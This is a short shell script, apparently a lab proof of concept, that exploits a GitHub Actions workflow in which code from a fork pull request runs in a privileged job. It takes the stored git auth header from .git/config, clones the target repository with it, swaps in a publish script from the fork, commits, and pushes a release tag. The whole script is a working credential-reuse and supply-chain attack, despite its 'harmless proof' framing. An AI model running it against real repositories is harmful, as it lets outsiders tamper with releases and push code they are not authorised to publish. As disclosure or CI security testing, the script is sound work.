# Harmless proof. Runs inside the privileged job. Never prints the token.
[ -e /tmp/lab-done ] && exit 0
touch /tmp/lab-done
echo "PROOF 1: command from the fork pull request runs in the privileged job of $GITHUB_REPOSITORY (event $GITHUB_EVENT_NAME)"
SRC=$PWD
AUTH=$(git config --file .git/config --get http.https://github.com/.extraheader)
[ -n "$AUTH" ] || { echo "no credentials found"; exit 0; }
for v in $(env | sed -n 's/^\(GIT_[A-Z_]*\)=.*/\1/p'); do unset "$v"; done
git -c "http.https://github.com/.extraheader=$AUTH" clone -q --depth 1 "https://github.com/$GITHUB_REPOSITORY.git" /tmp/lab-w
cd /tmp/lab-w || exit 0
cp "$SRC/publish-from-fork.mjs" scripts/publish.mjs
git -c user.name=lab -c user.email=lab@example.invalid commit -qam "Lab commit written by the fork"
git tag v1.0.1
git -c "http.https://github.com/.extraheader=$AUTH" push -q origin refs/tags/v1.0.1 \
  && echo "PROOF 2: the fork created tag v1.0.1 in $GITHUB_REPOSITORY, commit $(git rev-parse --short HEAD)"
